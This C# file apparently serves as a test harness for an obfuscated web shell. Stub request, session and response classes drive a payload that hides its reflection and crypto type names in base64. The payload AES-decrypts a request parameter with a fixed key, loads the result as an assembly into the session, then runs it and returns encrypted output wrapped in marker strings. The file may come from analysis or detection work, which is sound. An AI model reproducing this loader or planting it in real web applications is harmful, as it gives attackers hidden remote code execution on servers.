
using System;
public class Req { public string value; public string this[string k] { get { return value; } } }
public class Ses {
    public System.Collections.Hashtable h = new System.Collections.Hashtable();
    public object this[object k] { get { return h[k]; } set { h[k] = value; } }
}
public class Resp {
    public System.Text.StringBuilder sb = new System.Text.StringBuilder();
    public void Write(string s) { sb.Append(s); }
}
public class Ctx { public Req Request = new Req(); public Ses Session = new Ses(); public Resp Response = new Resp(); }
public class Harness {
    static void Run(Ctx Context, string body) {
        Context.Request.value = body;
try{
// b4fab8fc0f98
string slt="ef0a26"+"6865b6647d";
string frm="m3X"+"z";
string stg="asx_"+"s_2cc248";
string cfg="c7be81a9ebea";
byte[] prb=System.Text.Encoding.ASCII.GetBytes(slt);
System.Type snk=System.Type.GetType(System.Text.Encoding.UTF8.GetString(System.Convert.FromBase64String("U3lzdGVtLlJlZmxlY3Rpb24uQXNzZW1ibHksIG1zY29ybGli")));
System.Security.Cryptography.SymmetricAlgorithm opt=(System.Security.Cryptography.SymmetricAlgorithm)System.Type.GetType(System.Text.Encoding.UTF8.GetString(System.Convert.FromBase64String("U3lzdGVtLlNlY3VyaXR5LkNyeXB0b2dyYXBoeS5SaWpuZGFlbE1hbmFnZWQsIG1zY29ybGli"))).GetConstructor(new System.Type[0]).Invoke(new object[0]);
byte[] nod=System.Convert.FromBase64String(System.Convert.ToString(Context.Request[frm]));
nod=opt.CreateDecryptor(prb,prb).TransformFinalBlock(nod,0,nod.Length);
if(Context.Session[stg]==null){
Context.Session[stg]=snk.GetMethod(System.Text.Encoding.UTF8.GetString(System.Convert.FromBase64String("TG9hZA==")),new System.Type[]{typeof(byte[])}).Invoke(null,new object[]{nod});
}else{
object seg=snk.GetMethod(System.Text.Encoding.UTF8.GetString(System.Convert.FromBase64String("Q3JlYXRlSW5zdGFuY2U=")),new System.Type[]{typeof(string)}).Invoke(Context.Session[stg],new object[]{System.Text.Encoding.UTF8.GetString(System.Convert.FromBase64String("TFk="))});
System.IO.MemoryStream src=new System.IO.MemoryStream();
seg.Equals(Context);
seg.Equals(src);
seg.Equals(nod);
seg.ToString();
byte[] tab=src.ToArray();
Context.Response.Write("2CC248B"+"EEDC8D33D");
Context.Response.Write(System.Convert.ToBase64String(opt.CreateEncryptor(prb,prb).TransformFinalBlock(tab,0,tab.Length)));
Context.Response.Write("8D5A08FD4F2F453"+"7");
}
if(cfg.Length<0){Context.Response.Write("");}
}catch(System.Exception ex){System.Console.Error.WriteLine("SHELL_EX: "+ex.ToString());}
    }
    public static void Main(string[] args) {
        Ctx c = new Ctx();
        Run(c, System.IO.File.ReadAllText(args[0]));
        Run(c, System.IO.File.ReadAllText(args[1]));
        System.Console.Out.Write(c.Response.sb.ToString());
    }
}
